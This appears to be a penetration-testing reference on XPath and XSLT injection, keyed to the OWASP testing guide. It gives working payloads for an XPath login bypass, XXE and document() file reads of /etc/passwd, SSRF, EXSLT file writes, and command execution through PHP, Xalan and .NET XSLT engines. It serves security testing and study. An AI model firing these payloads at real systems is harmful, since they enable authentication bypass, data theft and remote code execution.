# XPath & XSLT Injection

## XPath Injection (WSTG-INPV-09)

Same logic as SQLi, applied to XML-backed data stores queried via XPath — **XPath has no ACL concept**, so a successful injection reaches the *entire* document, not just permitted rows.

```
Query: string(//user[username/text()='gandalf' and password/text()='!c3']/account/text())
Input: username = ' or '1' = '1
       password = ' or '1' = '1
→ string(//user[username/text()='' or '1' = '1' and password/text()='' or '1' = '1']/account/text())
```
Always-true condition authenticates without valid credentials. Start with a single `'` to trigger a syntax error and confirm the injection point, same as SQLi. No error messages / no visible structure → fall back to **Blind XPath Injection** (same bit-by-bit inference as blind SQLi); the extraction method (structure recovery with `count`/`name`/`substring`, XPath 1.0 vs 2.0 primitives, OOB with `doc()`, bounded automation) is in `soap-nested-xxe-blind-xpath.md`.

## XSLT Injection

User input reaches an XSLT stylesheet/transform applied to XML data (`document.transformNode()` client-side, or a server-side `TransformerFactory`/`libxslt`/`XSL::Transform` call) — XSLT has its own file I/O and (in some engines) scripting extensions, so injection reaches file read, SSRF, file write, and RCE depending on the processor.

**Determine the vendor/version** first — error messages and supported extension-function namespaces fingerprint the engine (libxslt, Saxon, Xalan, .NET `XslCompiledTransform`, PHP `XSLTProcessor`) and determine which primitives below are available:
```xml
<xsl:value-of select="system-property('xsl:vendor')"/>
<xsl:value-of select="system-property('xsl:version')"/>
```

**External entity via the stylesheet** — an XSLT document is itself XML, so a DOCTYPE with an external entity works like classic XXE (`references/xxe.md`) if the stylesheet itself is attacker-controlled:
```xml
<?xml version="1.0"?>
<!DOCTYPE xsl:stylesheet [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">&xxe;</xsl:template>
</xsl:stylesheet>
```

**Read files and SSRF using `document()`** — the built-in `document()`
function fetches an external resource by URI, independent of any DTD:
```xml
<xsl:value-of select="document('file:///etc/passwd')"/>
<xsl:value-of select="document('http://internal-service:8080/')"/>
```

**Write files with the EXSLT extension** — where EXSLT (or a
processor-specific extension namespace) is enabled, `exsl:document`
writes attacker-controlled content to an attacker-controlled path:
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:exsl="http://exslt.org/common" extension-element-prefixes="exsl">
  <xsl:template match="/">
    <exsl:document href="/tmp/pwned.txt" method="text">pwned</exsl:document>
  </xsl:template>
</xsl:stylesheet>
```

**RCE with the PHP wrapper** — `XSLTProcessor::registerPHPFunctions()` exposes arbitrary PHP functions (including `system`/`exec`) as callable XSLT extension functions if enabled:
```xml
<xsl:value-of select="php:function('system','id')" xmlns:php="http://php.net/xsl"/>
```

**RCE with Java** — Saxon and Xalan both support calling arbitrary static Java methods as extension functions when the processor's default security manager isn't restricted:
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime">
  <xsl:template match="/">
    <xsl:variable name="rtobject" select="rt:getRuntime()"/>
    <xsl:value-of select="rt:exec($rtobject,'id')"/>
  </xsl:template>
</xsl:stylesheet>
```

**RCE with native .NET** — `System.Xml.Xsl.XslCompiledTransform` with
scripting enabled (`XsltSettings.TrustedXslt`, or the legacy
`.EnableScript` on .NET Framework) allows an embedded `<msxsl:script>`
block to run arbitrary C#/JScript inline:
```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" xmlns:msxsl="urn:schemas-microsoft-com:xslt" xmlns:cs="http://mycompany.com/mynamespace">
  <msxsl:script language="C#" implements-prefix="cs">
    public string xml() { return System.Diagnostics.Process.Start("cmd.exe", "/c calc.exe").ToString(); }
  </msxsl:script>
  <xsl:template match="/">
    <xsl:value-of select="cs:xml()"/>
  </xsl:template>
</xsl:stylesheet>
```

Cross-reference: the same primitive appears inside SAML assertion processing — see `web-authz`'s SAML Injection section for the XSLT-transform-injection variant scoped to a SAML `Response`'s signature-transform chain.
